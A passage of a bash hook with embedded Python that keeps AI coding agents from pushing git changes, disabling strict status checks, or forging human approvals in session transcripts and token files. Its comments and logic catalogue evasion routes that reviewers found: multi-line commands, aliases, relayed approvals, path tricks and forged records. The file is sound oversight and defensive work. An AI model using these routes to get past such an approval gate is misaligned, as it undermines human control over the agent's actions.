        a = low.find("<user_query>", pos)
        if a < 0:
            break
        b = low.find("</user_query>", a)
        if b < 0:
            return None
        out.append(text[a + len("<user_query>"):b])
        pos = b + len("</user_query>")
    return out

# Harness blocks that may sit beside <user_query> in a Cursor or Grok record.
# Anything else outside the queries (a speaker, a relay line, an unknown tag)
# means the message does not approve.
_QUERY_WRAPPERS = ("timestamp", "system_reminder", "system-reminder", "system_notification",
                   "user_info", "attached_files", "open_and_recently_viewed_files", "git_status",
                   "project_layout", "rules", "cursor_commands")

def _strip_blocks(text, tags):
    """text with every <tag>...</tag> block of the given tags removed, by
    str.find with a per-tag cursor (linear); None when a block is not closed."""
    low = text.lower()
    nxt = {tag: low.find("<%s>" % tag) for tag in tags}
    out, pos = [], 0
    while True:
        for tag in tags:
            if 0 <= nxt[tag] < pos:
                nxt[tag] = low.find("<%s>" % tag, pos)
        live = [(i, tag) for tag, i in nxt.items() if i >= 0]
        if not live:
            out.append(text[pos:])
            return "".join(out)
        i, tag = min(live)
        j = low.find("</%s>" % tag, i)
        if j < 0:
            return None
        out.append(text[pos:i])
        pos = j + len("</%s>" % tag)

_APPROVAL_WORDS = re.compile(
    r"approve\s+(?:push|release|strict)|you\s+may\s+(?:push|disable)|proceed\s+with\s+push"
    r"|promote\s+to\s+main|release\s+approved|strict[ -]?disable\s+approved")
# A relay lead-in names a speaker or a relay act ("Relaying Matt's words",
# "Here is Matt's reply", "his next message follows") and holds no approval
# itself. Plain words like "below" or a trailing colon in the human's own
# message are not lead-ins.
_LEAD_IN_WORDS = re.compile(
    r"\b(?:matt|human|the\s+user|owner|operator|orchestrator"
    r"|coordinator|said|says|wrote|writes|typed|types|told|tells|relay\w*|(?<!fast-)forward\w*|quot\w*"
    r"|pasted|pasting|verbatim|on\s+behalf\s+of|next\s+message|message\s+after|messages?\s+down"
    r"|prompts?\s+down)\b")
# The window counts messages of more than three words, so "ok", "yes" or
# "go on" spacers between a lead-in and the approval do not push the
# lead-in out of reach. It looks back at most _LEAD_IN_REACH messages.
_LEAD_IN_WINDOW = 3
_LEAD_IN_REACH = 10
# The user folder in a home path (/Users/<name>/ or /home/<name>/) names a
# folder, not a speaker: pasted terminal output must not read as a relay.
# Only that one plain word is ignored. A name with nothing below it and the
# rest of the path still count, and so does "users" inside a longer path.
_HOME_FOLDER = re.compile(r"(?<![\w.-])/(?:users|home)/[a-z0-9_]+(?=/\.?\w)")

def relay_lead_in(msg):
    """True when a message reads as the lead-in to relayed text, so a human
    approval within the next _LEAD_IN_WINDOW messages does not count.
    "Matt said approve push" is a (rejected) relay, not a lead-in."""
    if not isinstance(msg, str) or isinstance(msg, _Answer):
        return False
    text = unicodedata.normalize("NFKC", msg[-2000:]).lower()
    return (bool(_LEAD_IN_WORDS.search(_HOME_FOLDER.sub("/~", text)))
            and not _APPROVAL_WORDS.search(text))

def approval_at(msgs, i):
    """Reject every direct approval within reach of a relay lead-in."""
    direct = direct_approval_text(msgs[i])
    if not direct:
        return direct
    counted = 0
    for j in range(i - 1, max(-1, i - 1 - _LEAD_IN_REACH), -1):
        m = msgs[j]
        if relay_lead_in(m):
            return ""
        # A repeated approval is not a spacer: retyping it must not outlast
        # the lead-in that voided it.
        if isinstance(m, str) and len(m.split()) > 3 and not direct_approval_text(m):
            counted += 1
            if counted >= _LEAD_IN_WINDOW:
                break
    return direct

def next_approval_counts(msgs):
    """Whether an approval typed now would count. Refusals ask for one only
    when it would."""
    return bool(approval_at(msgs + ["approve push"], len(msgs)))

def direct_approval_text(msg):
    """msg when it is nothing but an approval typed by the human, else "".
    Search approval phrases (never revoke phrases) in this text only."""
    if not isinstance(msg, str):
        return ""
    if isinstance(msg, _Answer):
        # Keep every answer that passes the shape rule, so an earlier
        # "Continue" cannot hide a later "Approve push". Each value is
        # already limited to an approval question (see _structured_answers).
        kept = []
        for value in msg.values:
            value = _label(value)
            if direct_approval_text(value):
                kept.append(value)
        return " | ".join(kept)
    text = msg.replace("\r\n", "\n").replace("\r", "\n")
    if "<user_query>" in text.lower():
        queries = _user_queries(text)
        rest = _strip_blocks(text, ("user_query",) + _QUERY_WRAPPERS)
        if not queries or rest is None or rest.strip():
            return ""
        # Approval wording inside a harness block (a relay pasted into
        # <rules> or an attached file) voids the bare query beside it.
        outside = _strip_blocks(text, ("user_query",))
        if outside is None or _APPROVAL_WORDS.search(outside.lower()):
            return ""
        text = "\n".join(queries)
    if len(text) > 4 * _APPROVAL_MAX_CHARS:
        return ""
    text = unicodedata.normalize("NFKC", text)
    text = "".join(ch for ch in text if unicodedata.category(ch) != "Cf")
    text = " ".join(text.split())
    if text.lower().startswith(_STATUS_PING):
        text = text[len(_STATUS_PING):].strip()
    if not text or len(text) > _APPROVAL_MAX_CHARS:
        return ""
    return text if _APPROVAL_ONLY.fullmatch(text.lower()) else ""
PYLIB


# Check if command matches any RED pattern. Takes the ALREADY-NORMALIZED
# command (see NORMALIZED_CMD below) -- normalization happens exactly once,
# shared with is_strict_disable_action, not per-function.
is_red_action() {
  local normalized="$1"
  [[ -s "$PATTERNS_FILE" ]] || return 1
  local TMP_PAT rc=0
  TMP_PAT="$(mktemp)"
  grep -v '^\s*#' "$PATTERNS_FILE" | grep -v '^\s*$' > "$TMP_PAT" || true
  if [[ ! -s "$TMP_PAT" ]]; then
    rm -f "$TMP_PAT"
    return 1
  fi
  printf '%s' "$normalized" | grep -qE -f "$TMP_PAT" 2>/dev/null || rc=$?
  rm -f "$TMP_PAT"
  # rc=2 means grep encountered an error (e.g., malformed pattern in file).
  # Fail closed: treat as a RED action so the approval gate fires rather than
  # silently allowing an unblocked push due to a broken patterns file.
  [[ $rc -eq 2 ]] && return 0
  return $rc
}

# Matches (a) the promotion-strict-toggle.sh wrapper's `disable` subcommand,
# under any invocation prefix (bash/relative/absolute path), and (b) ANY `gh
# api` invocation that references the required_status_checks REST endpoint
# or the requiresStrictStatusChecks GraphQL field, regardless of how the
# boolean payload is encoded. Deliberately does NOT try to also match
# `strict=false`/`strict:false` as a co-requirement -- an earlier version
# did, and code-review-battery (2026-07-17) confirmed live that trivial,
# non-adversarial syntax variance evades a value-anchored match: a quoted
# value (`-F strict='false'`), `--input`/stdin JSON-body indirection (the
# boolean never appears as literal text next to `required_status_checks` at
# all), and the GraphQL field name `requiresStrictStatusChecks` (no `=`, no
# `required_status_checks` substring) each independently bypassed it with
# ZERO gate of any kind (logged as plain `not-red`). Matching on `gh api` +
# endpoint/field-name alone trades a rare false positive (an ad-hoc,
# hand-typed READ of this endpoint via raw `gh api` -- already discouraged
# by the runbook in favor of the wrapper's `status` subcommand) for zero
# false negatives on the actual weakening action. See the STRICT-DISABLE
# GATE header comment above for why this is kept out of the shared patterns
# file / is_red_action entirely.
readonly STRICT_DISABLE_PATTERN='(^|[^A-Za-z0-9_])(bash[[:space:]]+)?([./A-Za-z0-9_-]*/)?promotion-strict-toggle\.sh[[:space:]]+disable([[:space:]]|$)|(^|[^A-Za-z0-9_])gh[[:space:]]+api[[:space:]]+.*(required_status_checks|requiresStrictStatusChecks)'

is_strict_disable_action() {
  local normalized="$1"
  printf '%s' "$normalized" | grep -qE "$STRICT_DISABLE_PATTERN"
}

# Normalize once, shared by both checks below -- performance-analyst review
# (2026-07-17) found this hook forking a python3 process TWICE per Bash tool
# call (once inside each check, on byte-identical input) even for ordinary,
# non-RED commands like `ls`, roughly doubling this hot-path hook's latency
# for zero benefit. Grep matches per physical line by default, so a
# multi-line command is invisible to every pattern below even though the
# BLOCKED message elsewhere already flattens newlines for display
# (code-review-battery round 2, 2026-07-12: confirmed a full RED-gate bypass
# for every category, not just push). A plain `tr '\n' ' '` is not
# sufficient: bash line-continuation (`git \` + newline + `  push origin x`,
# an ordinary idiom bash executes identically to the single-line form)
# leaves a literal backslash character between "git" and "push", still
# breaking the match -- the backslash-newline PAIR must be removed as bash
# itself removes it, not just the newline.
NORMALIZED_CMD="$(normalize_cmd "$CMD")" || {
  NORMALIZED_CMD="$CMD"
  # Falls back to the raw (unnormalized) command -- no worse than the
  # pre-fix behavior for is_red_action, not a new gap there, but now made
  # VISIBLE (guardian review, 2026-07-17: this hook silently degraded
  # multi-line RED-action detection with zero warning, inconsistent with the
  # same-diff fix that added an explicit warning for the identical
  # missing-python3 condition in public-repo-ip-check.sh/commit-msg).
  echo "WARNING: python3 unavailable -- RED/strict-disable detection degraded to single-physical-line matching only (a multi-line or backslash-continued command may not be recognized)." >&2
}

# TRUST-PATH GUARD (shipit issue 567). This gate trusts files an agent could
# otherwise write: session transcripts, the prompt-only Grok record, the
# single-use approval tokens and the consumed-token list. A forged line there
# is indistinguishable from the human (see FOUNDATIONAL TRUST LIMITATION), so
# the agent may not write them at all: a Write/Edit/MultiEdit/NotebookEdit to
# such a path, a Bash command that redirects into one or names one beside a
# program that can write files, or a Bash command that names the Grok prompt
# recorder is blocked. Paths match case-insensitively (APFS). Under
# ~/.claude/projects only *.jsonl session records are guarded, so Claude
# Code's own memory files stay writable. Reading (cat, grep, ls, and a read
# redirected elsewhere) stays allowed. Paths are resolved before they are
# compared (see PATH RESOLUTION above), and a shell script that a command
# runs is read and checked too. RESIDUAL, NOT CLOSABLE FROM COMMAND TEXT: a
# shell-side write whose path or program is built by a running process (a
# compiled helper, an interpreter script that computes the path, a file
# downloaded and then run) can still forge a record. The durable fix is a
# record the agent cannot write at all, not more words on a list.
# PATH RESOLUTION (shipit issue 567, round 3). The analyzer below resolves
# every path a tool call or command names before it compares: ANSI-C quoting
# ($'\x2e') is decoded, ~ and plain variables (G=git) are expanded, globs are
# expanded, symlinks are followed, // and ./ collapse, case is folded, and a
# hard link to the session record is caught by inode. A Bash command that
# names a trusted path is allowed only when its program is on a read-only
# list (cat, grep, jq, ls, ...) and nothing is redirected into a trusted path.
# A script run by a shell is read and checked the same way. It also reports
# pushes whose command name is not spelled "git": a variable, a glob
# (/usr/bin/gi?), a command substitution, or git's dashed exec-path programs
# (git-core/git-push). It stays static analysis: a path or program built by
# a running process (a compiled binary, a script that downloads another)
# is not visible to it.
IFS= read -r -d '' TRUST_ANALYZER_PY <<'PYLIB' || true
# Trust-path and push analyzer (shipit issue 567, round 3).
# argv: mode ("tool" or "bash"), text (file path or command), cwd.
# env: HOME, TRANSCRIPT. Prints two lines: a block reason or "", then
# "push" or "" (bash mode only). Paths are resolved (ANSI-C quoting decoded,
# ~ and simple variables expanded, globs expanded, symlinks followed, //
# and ./ collapsed, case folded) before they are compared, so the guard
# does not depend on how a path is spelled.
import fnmatch, glob, os, re, shlex, subprocess, sys

MODE, TEXT = sys.argv[1], sys.argv[2]
CWD = sys.argv[3] if len(sys.argv) > 3 and os.path.isdir(sys.argv[3]) else os.getcwd()
HOME = os.path.realpath(os.path.expanduser("~"))
TRANSCRIPT = os.environ.get("TRANSCRIPT", "")
RECORDER = "user-prompt-submit-record-transcript.sh"

def _real(p):
    try:
        return os.path.realpath(p)
    except Exception:
        return os.path.normpath(p)

T_REAL = _real(TRANSCRIPT).lower() if TRANSCRIPT else ""
try:
    T_STAT = os.stat(TRANSCRIPT) if TRANSCRIPT else None
except OSError:
    T_STAT = None

_TRUSTED_DIRS = [".claude/session-env", ".claude/consumed", ".grok", ".augment/sessions"]
_TRUSTED_ANY = ["grok-sessions", "agent-transcripts", "push-approval", "strict-disable-approval"]

def resolve(p, cwd):
    p = os.path.expanduser(p)
    if not os.path.isabs(p):
        p = os.path.join(cwd, p)
    return _real(p)

def trusted(real):
    """True when a resolved path is one the push gate trusts as the
    human's record, or a folder that holds such records."""
    low = real.lower()
    h = HOME.lower()
    rel = low[len(h) + 1:] if low.startswith(h + "/") else None
    if rel is not None:
        for d in _TRUSTED_DIRS:
            if rel == d or rel.startswith(d + "/"):
                return True
        if rel.startswith(".claude/projects"):
            parts = rel.split("/")
            # Claude Code memory files stay writable.
            if "memory" in parts[3:] and not low.endswith(".jsonl"):
                return False
            if low.endswith(".jsonl") or len(parts) <= 3:
                return True
    if any(seg in low for seg in _TRUSTED_ANY):
        return True
    if os.path.basename(low) == RECORDER:
        return True
    if T_REAL and low == T_REAL:
        return True
    if T_STAT is not None:
        try:
            st = os.stat(real)
            if (st.st_ino, st.st_dev) == (T_STAT.st_ino, T_STAT.st_dev):
                return True
        except OSError:
            pass
    return False

def ancestor_of_trusted(real):
    """A folder above a trusted folder (~, ~/.claude, ~/.claude/projects)."""
    low = real.lower().rstrip("/")
    roots = [os.path.join(HOME, d).lower() for d in _TRUSTED_DIRS + [".claude/projects"]]
    if T_REAL:
        roots.append(T_REAL)
    return any(r == low or r.startswith(low + "/") for r in roots)

# ---------- tool mode ----------
if MODE == "tool":
    real = resolve(TEXT, CWD) if TEXT else ""
    print("a path the push gate trusts: %s" % TEXT if real and trusted(real) else "")
    print("")
    sys.exit(0)

# ---------- bash mode ----------
_ESC = {"a": "\a", "b": "\b", "e": "\x1b", "E": "\x1b", "f": "\f", "n": "\n", "r": "\r",
        "t": "\t", "v": "\v", "\\": "\\", "'": "'", '"': '"', "?": "?"}

def _ansi_c(body):
    out, i = [], 0
    while i < len(body):
        c = body[i]
        if c != "\\" or i + 1 >= len(body):
            out.append(c); i += 1; continue
        n = body[i + 1]
        if n in _ESC:
            out.append(_ESC[n]); i += 2
        elif n == "x":
            m = re.match(r"[0-9a-fA-F]{1,2}", body[i + 2:])
            if m:
                out.append(chr(int(m.group(0), 16))); i += 2 + len(m.group(0))
            else:
                out.append("\\x"); i += 2
        elif n in "uU":
            m = re.match(r"[0-9a-fA-F]{1,%d}" % (4 if n == "u" else 8), body[i + 2:])
            if m:
                out.append(chr(int(m.group(0), 16))); i += 2 + len(m.group(0))
            else:
                out.append("\\" + n); i += 2
        elif n in "01234567":
            m = re.match(r"[0-7]{1,3}", body[i + 1:])
            out.append(chr(int(m.group(0), 8))); i += 1 + len(m.group(0))
        elif n == "c" and i + 2 < len(body):
            out.append(chr(ord(body[i + 2]) & 31)); i += 3
        else:
            out.append("\\" + n); i += 2
    return "".join(out)

def decode(text):
    """Replace $'...' with a plain single-quoted literal and $"..." with "..."."""
    def rep(m):
        lit = _ansi_c(m.group(1))
        return "'" + lit.replace("'", "'\\''") + "'"
    text = re.sub(r"\$'((?:[^'\\]|\\.)*)'", rep, text)
    return re.sub(r'\$"', '"', text)

DYN = "__DYNAMIC__"

def mark_dynamic(text):
    """$(...) and `...` are filled in at run time; keep one placeholder word."""
    for _ in range(4):
        new = re.sub(r"\$\([^()]*\)", DYN, text)
        new = re.sub(r"`[^`]*`", DYN, new)
        if new == text:
            break
        text = new
    return text

def tokens(text):
    text = re.sub(r"\\\n", "", text).replace("\n", " ; ")
    lex = shlex.shlex(text, posix=True, punctuation_chars=";&|()<>")
    lex.whitespace_split = True
    lex.commenters = ""
    out = []
    try:
        for t in lex:
            out.append(t)
    except ValueError:
        return text.replace(";", " ; ").replace("|", " | ").split()
    return out

SEP = {";", "&&", "||", "|", "&", "(", ")", "|&", ";;", "\n", "{", "}"}
REDIR_OUT = re.compile(r"^(\d*>>?|\d*>\||&>>?|>&)$")

def segments(toks):
    seg = []
    for t in toks:
        if t in SEP or (t and set(t) <= set(";&|()<>") and ("(" in t or ")" in t)) \
                or (t and set(t) <= set(";&|")):
            if seg:
                yield seg
            seg = []
        else:
            seg.append(t)
    if seg:
        yield seg

VAR = re.compile(r"\$(?:\{([A-Za-z_][A-Za-z0-9_]*)\}|([A-Za-z_][A-Za-z0-9_]*))")

def expand_vars(word, env):
    def rep(m):
        name = m.group(1) or m.group(2)
        if name in env:
            return env[name]
        if name in os.environ:
            return os.environ[name]
        return DYN
    return VAR.sub(rep, word)

def expand_paths(word, cwd):
    """Every path a word may name: itself, an --opt=value tail, and its glob matches."""
    cands = [word]
    if "=" in word:
        cands.append(word.split("=", 1)[1])
    out = []
    for c in cands:
        if not c or DYN in c:
            continue
        p = os.path.expanduser(c)
        if not os.path.isabs(p):
            p = os.path.join(cwd, p)
        if any(ch in p for ch in "*?["):
            try:
                out.extend(_real(g) for g in glob.glob(p)[:200])
            except Exception:
                pass
        out.append(_real(p))
    return out

READ_ONLY = set("""cat head tail less more grep egrep fgrep rg ag wc ls stat file jq diff cmp
sha1sum sha256sum shasum md5 md5sum strings du realpath readlink basename dirname test [ [[
echo printf cd pushd popd pwd od hexdump cut tr column nl fold expand true false
find""".split())
FIND_WRITE = {"-delete", "-exec", "-execdir", "-ok", "-okdir", "-fprint", "-fprint0", "-fprintf", "-fls"}
SHELLS = {"sh", "bash", "zsh", "dash", "ksh", "fish", "source", "."}
INTERP = {"python", "python3", "node", "ruby", "perl", "osascript", "php", "deno", "bun"}
WRAPPERS = {"env", "sudo", "command", "exec", "nice", "nohup", "time", "timeout", "xargs",
            "stdbuf", "builtin", "doas", "caffeinate", "eval"}

def via_eval(words, ci):
    return any(os.path.basename(w) == "eval" for w in words[:ci])
TRUST_HINT = re.compile(r"\.claude|\.grok|grok-sessions|agent-transcripts|\.augment|record-transcript|push-approval",
                        re.I)
# ~/.claude also holds settings and tools, which are not the human's record.
# Interpreter code may name it only as the parent of one named child that is
# not a record ('.claude/settings.json', join(home, '.claude', 'my-tool')).
# A bare ~/.claude could be walked, copied over or deleted, records included,
# so it is blocked, except to create the folder or to cd into it and remove
# one named child.
_RECORD_NAME = re.compile(r"\.grok|grok-sessions|agent-transcripts|\.augment|record-transcript"
                          r"|push-approval|strict-disable-approval", re.I)
_CLAUDE_RECORD = re.compile(r"projects|session-env|consumed|transcript", re.I)
_CLAUDE_DIR = re.compile(r"\.claude(?![\w-]|\.json\b)", re.I)
# A child joined on as its own string counts only after a string that is just
# ".claude": in f(home + '/.claude', 'x') the second one is another argument.
_CLAUDE_CHILD = re.compile(r"""(?:[\\/]+|(?<=['"`]\.claude)['"`]\s*[,/]\s*['"`]|\s&&\srm\s(?:-\w+\s)*(?=[\w.-]+/))"""
                           r"[\w.]{0,255}[a-z0-9][\w.-]{0,255}(?![\w.*?\[{$-]|[^\s'\"`]*\.\.)", re.I)
_CLAUDE_MKDIR = re.compile(r"mkdir\w*\((?:[^;\n()]|\(\)|\()*$")

def names_record(body):
    if _RECORD_NAME.search(body) or (TRANSCRIPT and os.path.basename(TRANSCRIPT) in body):
        return True
    mentions = list(_CLAUDE_DIR.finditer(body))
    if mentions and _CLAUDE_RECORD.search(body):
        return True
    return any(not _CLAUDE_CHILD.match(body, m.end())
               and not _CLAUDE_MKDIR.search(body[max(0, m.start() - 200):m.start()]) for m in mentions)

def command_index(words):
    i = 0
    while i < len(words):
        w = words[i]
        b = os.path.basename(w)
        if re.match(r"^[A-Za-z_][A-Za-z0-9_]*=", w) or b in WRAPPERS:
            i += 1
            continue
        if w.startswith("-") and i > 0 and os.path.basename(words[i - 1]) in WRAPPERS:
            i += 1
            continue
        break
    return i

def guard(text, cwd, depth=0):
    """A block reason when the command can write a trusted record, else ""."""
    text = mark_dynamic(decode(text))
    env = {}
    for seg in segments(tokens(text)):
        # Plain assignments (G=git) take effect for later words and segments.
        words, redir_targets, stdin_files, k = [], [], [], 0
        while k < len(seg):
            t = seg[k]
            if REDIR_OUT.match(t) and k + 1 < len(seg):
                redir_targets.append(expand_vars(seg[k + 1], env)); k += 2; continue
            if t == "<" and k + 1 < len(seg):
                stdin_files.append(expand_vars(seg[k + 1], env)); k += 2; continue
            if t in ("<<", "<<<", "<&", "<<-") and k + 1 < len(seg):
                k += 2; continue
            words.append(t); k += 1
        ci = command_index(words)
        for w in words[:ci]:
            m = re.match(r"^([A-Za-z_][A-Za-z0-9_]*)=(.*)$", w)
            if m:
                env[m.group(1)] = expand_vars(m.group(2), env)
        words = [expand_vars(w, env) for w in words]
        for t in redir_targets:
            for p in expand_paths(t, cwd):
                if trusted(p):
                    return "this command redirects output into a path the push gate trusts."
        if ci >= len(words):
            continue
        if via_eval(words, ci):
            r = guard(" ".join(shlex.quote(w) if w == DYN else w for w in words[ci:]), cwd, depth + 1) if depth < 2 else ""
            if r:
                return r
        cmd = os.path.basename(words[ci])
        args = words[ci + 1:]
        if cmd in ("cd", "pushd") and args and DYN not in args[-1]:
            cwd = resolve(args[-1], cwd)
            continue
        paths = [p for a in words[ci:] for p in expand_paths(a, cwd)]
        # Naming the prompt recorder blocks even for a reader: git's textconv
        # and filters, rg --pre, a planted cat and exec -a can all run a file
        # named as an argument, so agents cannot look at it at all.
        if any(os.path.basename(p.lower()) == RECORDER for p in paths):
            return "this command runs or copies the prompt recorder, which writes the record the push gate trusts."
        if cmd == "ln" and any(trusted(p) or ancestor_of_trusted(p) for p in
                               (pp for a in args if not a.startswith("-") for pp in expand_paths(a, cwd))):
            return "this command links a path the push gate trusts."
        hits = [p for p in paths if trusted(p)]
        if hits:
            if cmd not in READ_ONLY or (cmd == "find" and FIND_WRITE & set(args)):
                return "this command can write to a path the push gate trusts."
        # A script run by a shell or interpreter: read it and check it too.
        if depth < 2:
            if cmd in SHELLS or cmd in INTERP:
                j = next((n for n, a in enumerate(args) if re.match(r"^-[A-Za-z]*[ce][A-Za-z]*$", a)), None)
                if j is not None and j + 1 < len(args):
                    r = guard(args[j + 1], cwd, depth + 1) if cmd in SHELLS else (
                        "this command runs code that names a path the push gate trusts."
                        if names_record(args[j + 1]) else "")
                    if r:
                        return r
                scripts = [a for a in args if not a.startswith("-")][:1] if j is None else []
                for a in scripts + (stdin_files if cmd in SHELLS else []):
                    if a.startswith("-"):
                        continue
                    p = resolve(a, cwd)
                    if os.path.isfile(p) and os.path.getsize(p) < 1_000_000:
                        try:
                            body = open(p, encoding="utf-8", errors="replace").read()
                        except OSError:
                            continue
                        if cmd in SHELLS:
                            r = guard(body, cwd, depth + 1)
                        else:
                            r = ("this command runs a script that names a path the push gate trusts."
                                 if names_record(body) else "")
                        if r:
                            return r
    return ""

# ---------- push detection ----------
# Every git built-in and main command (git --list-cmds=builtins,main on git
# 2.43, plus newer ones such as replay, refs, backfill and last-modified),
# except the ones that publish or speak a transport: push, send-pack,
# http-push, receive-pack, subtree (checked above) and the remote-* helpers.
# A subcommand missing here is looked up as an alias and, with none, treated
# as a push, so a gap only over-blocks. A name counts as a built-in only when
# the installed git also lists it (git --list-cmds): on an older git a newer
# name such as backfill is not a command, so an alias of that name (for
# example alias.backfill=push) still runs, and its definition is checked.
BUILTIN = set("""add am annotate apply archive backfill bisect blame branch bugreport bundle cat-file check-attr
check-ignore check-mailmap check-ref-format checkout checkout--worker checkout-index cherry
cherry-pick citool clean clone column commit commit-graph commit-tree config count-objects
credential credential-cache credential-cache--daemon credential-store daemon describe diagnose
diff diff-files diff-index diff-pairs diff-tree difftool difftool--helper fast-export
fast-import fetch fetch-pack filter-branch fmt-merge-msg for-each-ref for-each-repo format-patch
fsck fsck-objects fsmonitor--daemon gc get-tar-commit-id grep gui hash-object help hook
http-backend http-fetch imap-send index-pack init init-db instaweb interpret-trailers
last-modified log ls-files ls-remote ls-tree mailinfo mailsplit maintenance merge merge-base
merge-file merge-index merge-octopus merge-one-file merge-ours merge-recursive
merge-recursive-ours merge-recursive-theirs merge-resolve merge-subtree merge-tree mergetool
mktag mktree multi-pack-index mv name-rev notes pack-objects pack-redundant pack-refs patch-id
pickaxe prune prune-packed pull quiltimport range-diff read-tree rebase reflog refs remote
repack replace replay repo request-pull rerere reset restore rev-list rev-parse revert rm
sh-i18n--envsubst shell shortlog show show-branch show-index show-ref sparse-checkout stage
stash status stripspace submodule submodule--helper switch symbolic-ref tag unpack-file
unpack-objects update-index update-ref update-server-info upload-archive
upload-archive--writer upload-pack var verify-commit verify-pack verify-tag version
web--browse whatchanged worktree write-tree lfs""".split())
PUSHES = {"push", "send-pack"}
VALUE_OPTS = {"-C", "-c", "--namespace", "--git-dir", "--work-tree", "--exec-path",
              "--super-prefix", "--config-env", "--list-cmds", "--attr-source"}

def is_git_word(w):
    b = os.path.basename(w)
    if b == "git":
        return True
    if any(ch in b for ch in "*?[") and fnmatch.fnmatchcase("git", b):
        return True
    return False

def dashed_push(w, rest):
    """git-push, git-send-pack or git-subtree push from git's exec path,
    spelled out or as a glob."""
    b = os.path.basename(w)
    names = ["git-push", "git-send-pack"]
    if any(fnmatch.fnmatchcase(n, b) for n in names) and (b.startswith("git") or any(c in b for c in "*?[")):
        return True
    if fnmatch.fnmatchcase("git-subtree", b) and "push" in rest[:2]:
        return True
    return False

# Names every git release since 2.0 ships as commands. Used only when the
# installed git cannot list its own commands (git --list-cmds is 2.18+).
_GIT_CORE = set("""add am apply archive bisect blame branch bundle cat-file checkout cherry-pick
clean clone commit config describe diff fetch format-patch gc grep help init log ls-files
ls-remote ls-tree merge merge-base mv notes pull rebase reflog remote reset rev-list rev-parse
revert rm shortlog show show-ref stash status submodule tag version worktree""".split())
_INSTALLED = None

def installed_git_commands():
    global _INSTALLED
    if _INSTALLED is None:
        try:
            # builtins and main only: "others" lists any git-* program on PATH,
            # which an agent could plant.
            out = subprocess.run(["git", "--list-cmds=builtins,main"], cwd=CWD,
                                 capture_output=True, text=True, timeout=5)
            names = set(out.stdout.split()) if out.returncode == 0 else set()
        except Exception:
            names = set()
        # git-lfs is an external program; it was trusted before this list existed.
        _INSTALLED = (names or _GIT_CORE) | {"lfs"}
    return _INSTALLED

# Which repo's config defines an alias is only knowable when git is the first
# command (nothing ran before it that could change directory, environment or
# config) and only the options below precede the alias. Otherwise repo is None
# and a non-inline alias counts as a push.
KEYWORDS = {"!", "if", "then", "elif", "else", "while", "until", "do", "coproc"}
SAFE_FLAGS = {"-P", "-p", "--no-pager", "--paginate", "--no-optional-locks",
              "--no-replace-objects", "--literal-pathspecs"}
SUBSTITUTION = re.compile(r"\$\(|`|<\(|>\(")

DURATION = re.compile(r"^(\d+(\.\d*)?|\.\d+)[smhd]?$")
ASSIGNMENT = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")

def real_index(words):
    """command_index, then past wrapper operands (timeout 10, nice -n 5,
    sudo -u me, env -C dir) to the command the wrapper runs."""
    i = command_index(words)
    if not any(os.path.basename(w) in WRAPPERS for w in words[:i]):
        return i
    while i < len(words):
        w = words[i]
        if is_git_word(w) or os.path.basename(w) in SHELLS:
            break
        if not (words[i - 1].startswith("-") or DURATION.match(w) or DYN in w):
            break
        i += 1
        while i < len(words) and (words[i].startswith("-") or DURATION.match(words[i])
                                  or ASSIGNMENT.match(words[i])
                                  or os.path.basename(words[i]) in WRAPPERS):
            i += 1
    return i

def step_into(repo, arg):
    """The directory after git -C arg, or None when it cannot be known."""
    if repo is None or arg is None or DYN in arg or any(ch in arg for ch in "$`*?[{"):
        return None
    if arg == "~" or arg.startswith("~/"):
        arg = os.path.expanduser(arg)
    elif arg.startswith("~"):
        return None
    path = os.path.join(repo, arg) if arg else repo
    return path if os.path.isdir(path) else None

def alias_value(name, inline, repo):
    if name.lower() in inline:
        return inline[name.lower()]
    if repo is None:
        return None
    found = set()
    # git 2.54+ also reads [alias "name"] command = ...
    for key in ("alias." + name, "alias." + name + ".command"):
        try:
            out = subprocess.run(["git", "config", "--get", key], cwd=repo,
                                 capture_output=True, text=True, timeout=5)
        except Exception:
            return None
        if out.returncode == 0:
            found.add(out.stdout.strip())
    # Two forms that disagree leave the winner unknown.
    return found.pop() if len(found) == 1 else None

def pushy(value):
    return bool(re.search(r"(^|[\s!])(push|send-pack|subtree)\b|^!|[$`]", value))

def command_positions(words):
    """Where the command may start. real_index only adds a candidate: it can
    guess an operand wrongly, so it never replaces command_index."""
    return sorted({command_index(words), real_index(words)})

def check_push(words, depth=0, repo=None, inherited=None):
    while words and words[0] in KEYWORDS:
        words = words[1:]
    return any(check_at(words, i, depth, repo, inherited) for i in command_positions(words))

def check_at(words, i, depth, repo, inherited):
    via_xargs = any(os.path.basename(w) == "xargs" for w in words[:i])
    if i >= len(words):
        return False
    head, rest = words[i], words[i + 1:]
    if dashed_push(head, rest):
        return True
    if DYN in head:
        # A command name filled in at run time: treat a push-shaped tail as a push.
        return any(w in PUSHES or w == "subtree" for w in rest)
    if not is_git_word(head):
        return False
    k, inline, overridable = i + 1, dict(inherited or {}), False
    while k < len(words):
        w = words[k]
        if w == "-C":
            repo = step_into(repo, words[k + 1] if k + 1 < len(words) else None)
            k += 2
            continue
        attached = w.startswith("-c") and len(w) > 2
        if w == "-c" or attached:
            pair = w[2:] if attached else (words[k + 1] if k + 1 < len(words) else "")
            key, _, val = pair.partition("=")
            if key.lower().startswith("alias.") and "." not in key[6:]:
                inline[key[6:].lower()] = val
            else:
                # Any other key can switch on an includeIf that redefines aliases.
                repo = None
                overridable = overridable or key.lower().startswith(("include", "alias."))
            k += 1 if attached else 2
            continue
        if w.startswith("--config-env"):
            overridable = True
        if w in VALUE_OPTS:
            repo = None
            k += 2
            continue
        if w.startswith("-"):
            if w not in SAFE_FLAGS:
                repo = None
            k += 1
            continue
        break
    if overridable:
        inline = {}
    if k >= len(words):
        return via_xargs
    sub = words[k]
    if sub in PUSHES:
        return True
    if sub == "subtree":
        return "push" in words[k + 1:k + 3]
    if DYN in sub or "$" in sub or "`" in sub:
        return True
    if sub in BUILTIN and sub in installed_git_commands():
        return False
    value = alias_value(sub, inline, repo)
    if value is None or pushy(value):
        return True
    return depth >= 3 or check_push(["git"] + shlex.split(value), depth + 1, repo, inline)

def push_like(text, depth=0):
    substitutes = SUBSTITUTION.search(text.replace("\\\n", "")) is not None
    text = mark_dynamic(decode(text))
    env = {}
    for n, seg in enumerate(segments(tokens(text))):
        words = [t for t in seg if not REDIR_OUT.match(t)]
        ci = command_index(words)
        for w in words[:ci]:
            m = re.match(r"^([A-Za-z_][A-Za-z0-9_]*)=(.*)$", w)
            if m:
                env[m.group(1)] = expand_vars(m.group(2), env)
        words = [expand_vars(w, env) for w in words]
        first = depth == 0 and n == 0 and not substitutes
        while words and words[0] in KEYWORDS:
            words = words[1:]
